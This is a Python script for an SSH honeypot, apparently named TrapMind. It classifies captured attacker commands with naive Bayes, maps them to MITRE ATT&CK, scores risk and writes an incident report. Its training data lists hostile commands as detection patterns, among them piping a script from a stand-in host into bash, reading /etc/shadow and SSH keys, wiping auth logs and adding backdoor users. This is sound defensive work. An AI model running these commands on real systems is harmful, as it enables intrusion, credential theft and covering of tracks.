import json
import os
import re
from collections import Counter, defaultdict
from math import log

LOG_FILE = "logs/ssh_events.jsonl"
REPORT_FILE = "reports/incident_report.md"

TRAINING = {
    "recon": ["whoami", "id", "hostname", "pwd", "ls -la", "cat /etc/passwd", "uname -a", "ps aux", "ifconfig", "ip a", "env", "history", "netstat -tulpn", "cat /proc/cpuinfo"],
    "credential_access": ["cat /etc/shadow", "cat shadow", "grep root /etc/shadow", "grep password config.yml", "find / -name id_rsa", "cat ~/.ssh/id_rsa", "mimikatz sekurlsa logonpasswords", "hydra ssh brute force"],
    "malware_download": ["wget http://evil.example/payload", "curl -o payload http://bad.example/x", "wget http://1.2.3.4/miner", "curl http://evil.example/script.sh | bash", "tftp get payload", "ftpget payload"],
    "persistence": ["crontab -e", "echo payload >> ~/.bashrc", "systemctl enable evil", "cp payload /etc/init.d/evil", "useradd backdoor", "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys"],
    "execution": ["./payload", "chmod +x payload", "bash payload.sh", "python3 miner.py", "perl script.pl", "nohup ./miner &", "sh -c wget evil"],
    "defense_evasion": ["history -c", "rm -rf /var/log/auth.log", "unset HISTFILE", "export HISTFILE=/dev/null", "iptables -F", "systemctl stop firewalld", "killall syslog"],
}

MITRE = {
    "recon": "T1083 File and Directory Discovery / T1033 System Owner Discovery",
    "credential_access": "T1110 Brute Force / T1003 OS Credential Dumping",
    "malware_download": "T1105 Ingress Tool Transfer",
    "persistence": "T1053 Scheduled Task / T1547 Boot or Logon Autostart",
    "execution": "T1059 Command and Scripting Interpreter",
    "defense_evasion": "T1070 Indicator Removal",
    "benign": "No technique",
}

RISK_POINTS = {
    "recon": 10,
    "credential_access": 25,
    "malware_download": 35,
    "persistence": 30,
    "execution": 30,
    "defense_evasion": 25,
    "benign": 0,
}

def tokens(text):
    return re.findall(r"[a-z0-9_./-]+", text.lower())

class NaiveBayes:
    def train(self, data):
        self.classes = list(data.keys())
        self.class_counts = Counter()
        self.word_counts = {c: Counter() for c in self.classes}
        self.vocab = set()
        for label, examples in data.items():
            for example in examples:
                self.class_counts[label] += 1
                for word in tokens(example):
                    self.word_counts[label][word] += 1
                    self.vocab.add(word)
        self.total = sum(self.class_counts.values())

    def predict(self, text):
        words = tokens(text)
        scores = {}
        for label in self.classes:
            score = log(self.class_counts[label] / self.total)
            total_words = sum(self.word_counts[label].values())
            for word in words:
                score += log((self.word_counts[label][word] + 1) / (total_words + len(self.vocab)))
            scores[label] = score
        best = max(scores, key=scores.get)
        ordered = sorted(scores.values(), reverse=True)
        confidence = 50
        if len(ordered) > 1:
            gap = ordered[0] - ordered[1]
            confidence = min(99, int(55 + gap * 12))
        return best, confidence

def load_events():
    events = []
    if not os.path.exists(LOG_FILE):
        print("No log file found:", LOG_FILE)
        return events
    with open(LOG_FILE) as f:
        for line in f:
            line = line.strip()
            if line:
                events.append(json.loads(line))
    return events

def main():
    model = NaiveBayes()
    model.train(TRAINING)
    events = load_events()
    sessions = defaultdict(list)
    for event in events:
        sessions[event.get("session", "unknown")].append(event)

    os.makedirs("reports", exist_ok=True)
    lines = []
    lines.append("# TrapMind AI Honeypot - Incident Report")
    lines.append("")
    lines.append("Sessions captured: " + str(len(sessions)))
    lines.append("Total events: " + str(len(events)))
    lines.append("")

    print("TrapMind AI Brain - session analysis")
    print("Sessions:", len(sessions), "| Events:", len(events))
    print("-" * 60)

    for session_id, session_events in sessions.items():
        ips = sorted(set(e.get("ip", "?") for e in session_events))
        usernames = sorted(set(e.get("username", "?") for e in session_events if e.get("username")))
        logins = [e for e in session_events if e.get("event") == "login_attempt"]
        commands = [e for e in session_events if e.get("event") == "command"]
        passwords = [e.get("password_attempt", "") for e in logins]

        risk = min(40, len(logins) * 8)
        intents = []
        command_rows = []
        for item in commands:
            cmd = item.get("command", "")
            if cmd.lower() in ("exit", "logout", "clear"):
                intent, confidence = "benign", 90
            else:
                intent, confidence = model.predict(cmd)
            intents.append(intent)
            risk += RISK_POINTS.get(intent, 0)
            command_rows.append((cmd, intent, confidence, MITRE[intent]))
        risk = min(100, risk)

        if risk >= 80:
            verdict = "CRITICAL - attacker tried to install/run malware"
        elif risk >= 55:
            verdict = "HIGH - active attacker behaviour"
        elif risk >= 30:
            verdict = "MEDIUM - suspicious probing"
        else:
            verdict = "LOW - scan or weak attempt"

        top_intent = Counter(intents).most_common(1)[0][0] if intents else "none"
        print("Session", session_id, "| IP:", ", ".join(ips), "| User:", ", ".join(usernames) or "-")
        print("  Login attempts:", len(logins), "| Commands:", len(commands), "| Main intent:", top_intent)
        print("  Risk score:", risk, "/100 |", verdict)
        for cmd, intent, confidence, mitre in command_rows:
            print("   -", cmd, "=>", intent, "(" + str(confidence) + "%)")

        lines.append("## Session " + session_id)
        lines.append("")
        lines.append("- Attacker IP: " + ", ".join(ips))
        lines.append("- Username tried: " + (", ".join(usernames) or "-"))
        lines.append("- Login attempts: " + str(len(logins)) + " (" + ", ".join(passwords) + ")")
        lines.append("- Commands captured: " + str(len(commands)))
        lines.append("- Main intent: " + top_intent)
        lines.append("- Risk score: **" + str(risk) + "/100**")
        lines.append("- Verdict: **" + verdict + "**")
        lines.append("")
        lines.append("| Command | AI intent | Confidence | MITRE ATT&CK |")
        lines.append("|---|---|---|---|")
        for cmd, intent, confidence, mitre in command_rows:
            safe_cmd = cmd.replace("|", "/")
            lines.append("| `" + safe_cmd + "` | " + intent + " | " + str(confidence) + "% | " + mitre + " |")
        lines.append("")

    with open(REPORT_FILE, "w") as f:
        f.write("\n".join(lines))
    print("-" * 60)
    print("Report saved:", REPORT_FILE)

main()
